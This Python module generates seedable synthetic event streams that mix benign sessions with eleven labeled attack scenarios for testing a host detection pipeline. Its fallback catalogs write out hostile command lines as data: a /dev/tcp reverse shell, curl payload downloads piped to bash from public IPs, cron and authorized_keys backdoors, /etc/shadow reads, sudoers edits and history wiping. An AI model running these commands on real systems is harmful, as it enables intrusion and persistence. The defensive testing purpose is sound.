"""Synthetic labeled event streams (clearly SYNTHETIC, seedable).

Used only for tests, pipeline development and ML training until real benign/attack
data exists. Commands are sampled from curated catalogs in ``eval/catalogs/`` (see
``eval/catalog_tool.py``): benign entries for three user profiles and attack entries
for eleven scenarios that exercise the rules/chains. A fixed seed yields exactly the
same stream, including event ids.

Every catalog string is a plain command line that is NEVER executed here; the
simulator only turns it into schema-valid ``process_exec`` / ``net_connect`` /
``file_change`` events with placeholder paths expanded per session.
"""

from __future__ import annotations

import json
import random
import uuid
from dataclasses import dataclass
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Sequence

from agent.schema import Event
from eval.catalog_tool import CATALOG_DIR, CatalogEntry, CatalogError, load_catalogs

SYNTHETIC_HOST = "synthetic-host"
DEFAULT_START = "2026-01-05T09:00:00.000Z"
BENIGN_PROFILES = ("office-user", "developer", "admin")
ATTACK_SCENARIOS = (
    "A04_download_exec_connect",
    "A01_reverse_shell",
    "A02_cron_persistence",
    "A03_authorized_keys",
    "A06_recon_burst",
    "A07_shadow_read",
    "A08_base64_exec",
    "A05_mass_file_change",
    "A09_history_tampering",
    "A10_slow_and_low",
    "A11_evasion",
)

PROFILE_USERS: dict[str, tuple[str, ...]] = {
    "office-user": ("alice", "bob", "carol"),
    "developer": ("dev", "sam", "maya"),
    "admin": ("root",),
}
ATTACK_USERS = ("alice", "bob", "dev", "sam")

# Attack destinations (real public IPs: Python's ipaddress treats TEST-NET ranges as
# private, so documentation ranges would never satisfy a dst_ip_public predicate).
ATTACK_DOWNLOAD_IP = "45.33.32.156"
ATTACK_SLOW_IP = "45.33.32.157"
REVERSE_SHELL_NET = ("10.0.0.9", 4444)

A10_SLOW_DELAY = (22.0, 30.0)  # > 60 s across four recon commands, so C002 must not fire


@dataclass(frozen=True)
class LabeledEvent:
    """One synthetic event with its ground-truth label and session scenario."""

    event: Event
    label: str  # "benign" | "attack"
    scenario: str
    host: str = SYNTHETIC_HOST

    def to_dict(self) -> dict[str, Any]:
        return {
            "event": self.event.model_dump(mode="json"),
            "label": self.label,
            "scenario": self.scenario,
        }


def _iso(epoch: float) -> str:
    return (
        datetime.fromtimestamp(epoch, tz=timezone.utc)
        .isoformat(timespec="milliseconds")
        .replace("+00:00", "Z")
    )


def _parse_iso(ts: str) -> float:
    return datetime.fromisoformat(ts.replace("Z", "+00:00")).timestamp()


def _expand(text: str, home: str, workdir: str) -> str:
    return text.replace("{HOME}", home).replace("{WORKDIR}", workdir)


class _Generator:
    def __init__(self, seed: int, start_ts: str, host: str) -> None:
        self.rng = random.Random(seed)
        self.now = _parse_iso(start_ts)
        self.host = host
        self._next_pid = 10000

    def new_pid(self) -> int:
        self._next_pid += self.rng.randint(1, 5)
        return self._next_pid

    def _event_id(self) -> str:
        return str(uuid.UUID(int=self.rng.getrandbits(128), version=4))

    def advance(self, low: float = 0.2, high: float = 2.0) -> float:
        self.now += self.rng.uniform(low, high)
        return round(self.now, 3)

    def process_event(
        self,
        *,
        pid: int,
        ppid: int,
        start_time: float,
        exe: str,
        cmdline: str,
        user: str,
        parent_exe: str | None = None,
        parent_cmdline: str | None = None,
        source: str = "auditd",
        preexisting: bool = False,
        exe_sha256: str | None = None,
    ) -> Event:
        return Event(
            schema_version="1.2",
            event_id=self._event_id(),
            host=self.host,
            ts=_iso(self.now),
            type="process_exec",
            source=source,
            process={
                "pid": pid,
                "ppid": ppid,
                "start_time": round(start_time, 3),
                "exe": exe,
                "cmdline": cmdline,
                "user": user,
                "uid": 0 if user == "root" else 1000,
                "parent_exe": parent_exe,
                "parent_cmdline": parent_cmdline,
                "preexisting": preexisting,
                "exe_sha256": exe_sha256,
            },
        )

    def net_event(
        self,
        *,
        pid: int,
        process_start_time: float,
        dst_ip: str,
        dst_port: int,
        direction: str = "outbound",
    ) -> Event:
        return Event(
            schema_version="1.2",
            event_id=self._event_id(),
            host=self.host,
            ts=_iso(self.now),
            type="net_connect",
            source="psutil",
            net={
                "pid": pid,
                "process_start_time": round(process_start_time, 3),
                "src_ip": "10.0.0.5",
                "src_port": self.rng.randint(32000, 60999),
                "dst_ip": dst_ip,
                "dst_port": dst_port,
                "proto": "tcp",
                "direction": direction,
            },
        )

    def file_event(self, *, pid: int, path: str, op: str) -> Event:
        return Event(
            schema_version="1.2",
            event_id=self._event_id(),
            host=self.host,
            ts=_iso(self.now),
            type="file_change",
            source="auditd",
            file={"pid": pid, "path": path, "op": op},
        )


class _Session:
    """One synthetic login session: sshd -> bash shell -> child commands."""

    def __init__(
        self,
        gen: _Generator,
        *,
        label: str,
        scenario: str,
        user: str,
        workdir: str,
    ) -> None:
        self.gen = gen
        self.label = label
        self.scenario = scenario
        self.user = user
        self.home = f"/home/{user}" if user != "root" else "/root"
        self.workdir = workdir
        self.events: list[LabeledEvent] = []
        self.sshd_pid = gen.new_pid()
        self.sshd_start = gen.advance(1.0, 5.0)
        self.shell_pid = gen.new_pid()
        self.shell_start = gen.advance(0.2, 1.5)
        self.add(
            gen.process_event(
                pid=self.sshd_pid,
                ppid=1,
                start_time=self.sshd_start,
                exe="/usr/sbin/sshd",
                cmdline="/usr/sbin/sshd -D",
                user="root",
                parent_exe="/lib/systemd/systemd",
                parent_cmdline="/sbin/init",
            )
        )
        self.add(
            gen.process_event(
                pid=self.shell_pid,
                ppid=self.sshd_pid,
                start_time=self.shell_start,
                exe="/bin/bash",
                cmdline="bash -i",
                user=self.user,
                parent_exe="/usr/sbin/sshd",
                parent_cmdline="/usr/sbin/sshd -D",
            )
        )

    def expand(self, text: str) -> str:
        return _expand(text, self.home, self.workdir)

    def add(self, item: LabeledEvent | Event) -> None:
        if isinstance(item, Event):
            self.events.append(LabeledEvent(item, self.label, self.scenario, self.gen.host))
        else:
            self.events.append(item)

    def child(self, exe: str, cmdline: str | None = None) -> tuple[int, float]:
        pid = self.gen.new_pid()
        start = self.gen.advance(0.3, 1.8)
        self.add(
            self.gen.process_event(
                pid=pid,
                ppid=self.shell_pid,
                start_time=start,
                exe=exe,
                cmdline=self.expand(cmdline) if cmdline is not None else exe,
                user=self.user,
                parent_exe="/bin/bash",
                parent_cmdline="bash -i",
                source="auditd",
            )
        )
        return pid, start

    def connect(self, pid: int, start: float, dst_ip: str, dst_port: int) -> None:
        self.gen.advance(0.1, 0.5)
        self.add(
            self.gen.net_event(
                pid=pid,
                process_start_time=start,
                dst_ip=dst_ip,
                dst_port=dst_port,
            )
        )

    def file(self, pid: int, path: str, op: str) -> None:
        self.gen.advance(0.1, 0.8)
        self.add(self.gen.file_event(pid=pid, path=self.expand(path), op=op))


# ---------------------------------------------------------------------------
# Catalog access + built-in fallbacks (used only when a catalog file is missing)


def _fallback_benign(profile: str) -> list[CatalogEntry]:
    if profile == "office-user":
        rows = [
            ("/usr/bin/ls", "ls -la {HOME}/Documents", None),
            ("/bin/ps", "ps aux", None),
            ("/usr/bin/df", "df -h", None),
            ("/usr/bin/python3", "python3 -c 'print(42)'", None),
            ("/usr/bin/curl", "curl -s http://127.0.0.1:8000/health", ("127.0.0.1", 8000)),
            ("/usr/bin/git", "git status", None),
            ("/usr/bin/firefox", "/usr/bin/firefox --new-tab https://example.org", ("93.184.216.34", 443)),
        ]
    elif profile == "developer":
        rows = [
            ("/usr/bin/git", "git status", None),
            ("/usr/bin/git", "git diff --stat", None),
            ("/usr/bin/python3", "python3 manage.py check", None),
            ("/usr/bin/curl", "curl -s http://127.0.0.1:8000/health", ("127.0.0.1", 8000)),
            ("/usr/bin/gcc", "gcc {WORKDIR}/hello.c -o {WORKDIR}/hello", None),
            ("/usr/bin/tar", "tar -czf {WORKDIR}/archive.tgz {WORKDIR}/hello.c", None),
            ("/usr/bin/grep", "grep -r TODO {WORKDIR}", None),
            ("/usr/bin/ls", "ls -la {WORKDIR}", None),
        ]
    else:
        rows = [
            ("/usr/bin/systemctl", "systemctl status sshd", None),
            ("/usr/bin/journalctl", "journalctl -n 20", None),
            ("/usr/local/bin/pip", "pip list", None),
            ("/usr/bin/ls", "ls -la /var/log", None),
            ("/bin/ps", "ps -ef", None),
            ("/usr/bin/ssh", "ssh -V", None),
        ]
    return [
        CatalogEntry(exe=exe, cmdline=cmd, net=net, tags=("fallback",)) for exe, cmd, net in rows
    ]


def _fallback_attack(scenario: str) -> list[CatalogEntry]:
    if scenario == "A04_download_exec_connect":
        return [
            CatalogEntry(
                "/usr/bin/curl",
                "curl -s http://45.33.32.156/payload -o /tmp/payload",
                role="download",
                net=(ATTACK_DOWNLOAD_IP, 80),
                path="/tmp/payload",
            )
        ]
    if scenario == "A01_reverse_shell":
        return [
            CatalogEntry(
                "/bin/bash",
                "bash -i >& /dev/tcp/10.0.0.9/4444 0>&1",
                role="shell",
                net=REVERSE_SHELL_NET,
            )
        ]
    if scenario == "A02_cron_persistence":
        return [
            CatalogEntry(
                "/bin/bash",
                "bash -c 'echo \"* * * * * root /tmp/x\" > /etc/cron.d/backdoor'",
                role="write",
                path="/etc/cron.d/backdoor",
                op="create",
            )
        ]
    if scenario == "A03_authorized_keys":
        return [
            CatalogEntry(
                "/bin/bash",
                "bash -c 'echo ssh-ed25519 AAAA >> /root/.ssh/authorized_keys'",
                role="write",
                path="/root/.ssh/authorized_keys",
                op="modify",
            )
        ]
    if scenario == "A06_recon_burst":
        return [
            CatalogEntry("/usr/bin/whoami", "whoami", role="recon"),
            CatalogEntry("/usr/bin/id", "id", role="recon"),
            CatalogEntry("/usr/bin/uname", "uname -a", role="recon"),
            CatalogEntry("/usr/bin/hostname", "hostname", role="recon"),
        ]
    if scenario == "A07_shadow_read":
        return [CatalogEntry("/bin/cat", "cat /etc/shadow", role="read")]
    if scenario == "A08_base64_exec":
        return [CatalogEntry("/bin/sh", "sh -c 'echo aWQ= | base64 -d | sh'", role="decode")]
    if scenario == "A09_history_tampering":
        return [
            CatalogEntry("/bin/bash", "history -c", role="command"),
            CatalogEntry("/usr/bin/rm", "rm {HOME}/.bash_history", role="command"),
            CatalogEntry("/usr/bin/truncate", "truncate {HOME}/.bash_history", role="command"),
            CatalogEntry("/bin/bash", "unset HISTFILE", role="command"),
        ]
    if scenario == "A10_slow_and_low":
        return [
            CatalogEntry(
                "/usr/bin/curl",
                "curl -sS http://45.33.32.157/updates/patch-2026.tar.gz -o /var/tmp/patch-2026.tar.gz",
                role="download",
                net=(ATTACK_SLOW_IP, 80),
                path="/var/tmp/patch-2026.tar.gz",
            )
        ]
    if scenario == "A11_evasion":
        rows = [
            ("/usr/sbin/iptables", "iptables -F", None, None),
            ("/usr/sbin/insmod", "insmod /tmp/rootkit.ko", None, None),
            ("/usr/bin/gcc", "gcc -o /tmp/bd /tmp/bd.c", None, None),
            ("/usr/bin/gdb", "gdb -p 1234", None, None),
            ("/usr/bin/nc", "nc -lvnp 4444", None, None),
            ("/usr/bin/nmap", "nmap -sS 10.0.0.0/24", None, None),
            ("/usr/sbin/useradd", "useradd -m -s /bin/bash svc-backup", None, None),
            ("/usr/bin/python3", "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'", None, None),
            ("/usr/bin/mkfifo", "mkfifo /tmp/f", None, None),
            (
                "/bin/bash",
                "curl -s http://45.33.32.156/x.sh | bash",
                (ATTACK_DOWNLOAD_IP, 80),
                None,
            ),
            (
                "/bin/bash",
                "bash -c 'echo \"svc ALL=(ALL) NOPASSWD:ALL\" >> /etc/sudoers.d/svc'",
                None,
                "/etc/sudoers.d/svc",
            ),
        ]
        return [
            CatalogEntry(exe, cmd, net=net, path=path, op="create" if path else None)
            for exe, cmd, net, path in rows
        ]
    return []


def _catalog_entries(
    catalogs: dict[str, Any], category: str, fallback: Sequence[CatalogEntry]
) -> list[CatalogEntry]:
    catalog = catalogs.get(category)
    entries = list(catalog.entries) if catalog is not None else []
    return entries if entries else list(fallback)


def _shuffled(rng: random.Random, entries: list[CatalogEntry]) -> list[CatalogEntry]:
    order = list(entries)
    rng.shuffle(order)
    return order


def _rotate(rng: random.Random, entries: list[CatalogEntry], variant: int) -> CatalogEntry:
    """Pick one entry, starting at a random offset and cycling across sessions.

    Consecutive sessions of the same scenario therefore walk the whole catalog, so a
    stream with a few attack sessions per scenario exercises every variant.
    """
    start = rng.randrange(len(entries))
    return entries[(start + variant) % len(entries)]


def _take(rng: random.Random, entries: list[CatalogEntry], count: int) -> list[CatalogEntry]:
    """Deterministic sample without replacement, cycling if more items are needed."""
    if not entries:
        return []
    pool = _shuffled(rng, entries)
    picked: list[CatalogEntry] = []
    while len(picked) < count:
        picked.extend(pool[: count - len(picked)])
        pool = _shuffled(rng, entries)
    return picked


# ---------------------------------------------------------------------------
# Benign sessions


def _generate_benign_session(
    gen: _Generator,
    profile: str,
    session_index: int,
    catalogs: dict[str, Any],
) -> list[LabeledEvent]:
    rng = gen.rng
    users = PROFILE_USERS[profile]
    user = users[rng.randrange(len(users))]
    home = f"/home/{user}" if user != "root" else "/root"
    if profile == "developer":
        workdir = f"{home}/projects/app"
    elif profile == "office-user":
        workdir = f"{home}/Documents"
    else:
        workdir = "/var/log" if rng.random() < 0.5 else "/etc"
    session = _Session(
        gen, label="benign", scenario=f"benign:{profile}", user=user, workdir=workdir
    )
    entries = _catalog_entries(
        catalogs, f"benign:{profile}", _fallback_benign(profile)
    )
    n_commands = rng.randint(5, 13)
    plan = _take(rng, entries, n_commands)
    for step, entry in enumerate(plan):
        pid, start = session.child(entry.exe, entry.cmdline)
        if entry.net is not None:
            session.connect(pid, start, entry.net[0], entry.net[1])
        if rng.random() < 0.14:
            op = rng.choice(["create", "modify"])
            path = f"{home}/Documents/notes_{session_index}_{step}.txt"
            session.file(pid, path, op)
        gen.advance(1.0, 9.0)
    return session.events


# ---------------------------------------------------------------------------
# Attack sessions


def _generate_attack_session(
    gen: _Generator, scenario: str, catalogs: dict[str, Any], variant: int = 0
) -> list[LabeledEvent]:
    rng = gen.rng
    user = ATTACK_USERS[rng.randrange(len(ATTACK_USERS))]
    workdir = f"/home/{user}/work"
    session = _Session(
        gen, label="attack", scenario=scenario, user=user, workdir=workdir
    )
    entries = _catalog_entries(
        catalogs, f"attack:{scenario}", _fallback_attack(scenario)
    )

    if scenario == "A04_download_exec_connect":
        entry = _rotate(rng, entries, variant)
        ip, port = entry.net or (ATTACK_DOWNLOAD_IP, 80)
        payload = entry.path or "/tmp/payload"
        pid, start = session.child(entry.exe, entry.cmdline)
        session.connect(pid, start, ip, port)
        gen.advance(0.5, 3.0)
        session.child("/usr/bin/chmod", f"chmod +x {payload}")
        gen.advance(1.0, 4.0)
        exec_pid, exec_start = session.child(payload, payload)
        session.connect(exec_pid, exec_start, ip, 443)
    elif scenario == "A01_reverse_shell":
        entry = _rotate(rng, entries, variant)
        ip, port = entry.net or REVERSE_SHELL_NET
        pid, start = session.child(entry.exe, entry.cmdline)
        session.connect(pid, start, ip, port)
    elif scenario == "A02_cron_persistence":
        entry = _rotate(rng, entries, variant)
        pid, _ = session.child(entry.exe, entry.cmdline)
        session.file(pid, entry.path or "/etc/cron.d/backdoor", entry.op or "create")
    elif scenario == "A03_authorized_keys":
        entry = _rotate(rng, entries, variant)
        pid, _ = session.child(entry.exe, entry.cmdline)
        session.file(pid, entry.path or "{HOME}/.ssh/authorized_keys", entry.op or "modify")
    elif scenario == "A06_recon_burst":
        plan = _take(rng, entries, max(4, min(len(entries), rng.randint(4, 6))))
        for entry in plan:
            session.child(entry.exe, entry.cmdline)
            gen.advance(0.5, 3.0)
    elif scenario == "A07_shadow_read":
        entry = _rotate(rng, entries, variant)
        session.child(entry.exe, entry.cmdline)
    elif scenario == "A08_base64_exec":
        entry = _rotate(rng, entries, variant)
        session.child(entry.exe, entry.cmdline)
    elif scenario == "A09_history_tampering":
        plan = _take(rng, entries, rng.randint(1, 3))
        for entry in plan:
            session.child(entry.exe, entry.cmdline)
            gen.advance(1.0, 5.0)
    elif scenario == "A10_slow_and_low":
        entry = _rotate(rng, entries, variant)
        ip, port = entry.net or (ATTACK_SLOW_IP, 80)
        pid, start = session.child(entry.exe, entry.cmdline)
        session.connect(pid, start, ip, port)
        gen.advance(25.0, 40.0)
        # SUID hunt then four discovery commands, each spaced beyond the C002 window.
        session.child("/usr/bin/find", "find / -perm -4000 -type f 2>/dev/null")
        for exe, cmdline in (
            ("/usr/bin/whoami", "whoami"),
            ("/usr/bin/id", "id"),
            ("/usr/bin/uname", "uname -a"),
            ("/usr/bin/hostname", "hostname"),
        ):
            gen.advance(*A10_SLOW_DELAY)
            session.child(exe, cmdline)
    elif scenario == "A11_evasion":
        plan = _take(rng, entries, max(6, min(len(entries), rng.randint(6, 9))))
        for entry in plan:
            pid, start = session.child(entry.exe, entry.cmdline)
            if entry.net is not None:
                session.connect(pid, start, entry.net[0], entry.net[1])
            if entry.path is not None:
                session.file(pid, entry.path, entry.op or "create")
            gen.advance(0.5, 4.0)
    else:  # A05_mass_file_change
        for index in range(rng.randint(10, 16)):
            session.file(
                session.shell_pid,
                f"/tmp/edr_sandbox/victim_{index}.txt",
                rng.choice(["modify", "delete", "rename"]),
            )
    gen.advance(2.0, 10.0)
    return session.events


def generate_labeled_events(
    *,
    seed: int = 0,
    n_benign_sessions: int = 30,
    n_attack_sessions: int = 12,
    start_ts: str = DEFAULT_START,
    host: str = SYNTHETIC_HOST,
    catalog_dir: str | Path | None = None,
) -> list[LabeledEvent]:
    """Generate a deterministic labeled stream of benign + attack sessions.

    Benign profiles and attack scenarios cycle by index, and the session order is
    shuffled with the seeded RNG so attacks and benign work are mixed across the
    whole time span (a benign-only morning followed by an attack evening would let
    time-of-day features separate the labels for free). Catalog commands are sampled
    with the seeded RNG. If catalog files are missing the built-in fallbacks keep
    old streams working.
    """
    directory = Path(catalog_dir) if catalog_dir is not None else CATALOG_DIR
    try:
        catalogs = load_catalogs(directory)
    except (CatalogError, OSError, json.JSONDecodeError):
        catalogs = {}
    gen = _Generator(seed, start_ts, host)
    plan: list[tuple[str, str, int]] = [
        ("benign", BENIGN_PROFILES[i % len(BENIGN_PROFILES)], i)
        for i in range(max(0, n_benign_sessions))
    ]
    plan.extend(
        ("attack", ATTACK_SCENARIOS[i % len(ATTACK_SCENARIOS)], i)
        for i in range(max(0, n_attack_sessions))
    )
    gen.rng.shuffle(plan)
    events: list[LabeledEvent] = []
    variants: dict[str, int] = {}
    for kind, name, index in plan:
        if kind == "benign":
            events.extend(_generate_benign_session(gen, name, index, catalogs))
        else:
            variant = variants.get(name, 0)
            variants[name] = variant + 1
            events.extend(_generate_attack_session(gen, name, catalogs, variant))
        gen.advance(30.0, 240.0)  # idle period between work sessions
    return events


# Friendly alias used in docs/notebooks.
generate_stream = generate_labeled_events


def events_only(items: list[LabeledEvent]) -> list[Event]:
    return [item.event for item in items]


def write_jsonl(items: list[LabeledEvent], path: str | Path) -> Path:
    target = Path(path)
    target.parent.mkdir(parents=True, exist_ok=True)
    with target.open("w", encoding="utf-8") as handle:
        for item in items:
            handle.write(json.dumps(item.to_dict()) + "\n")
    return target
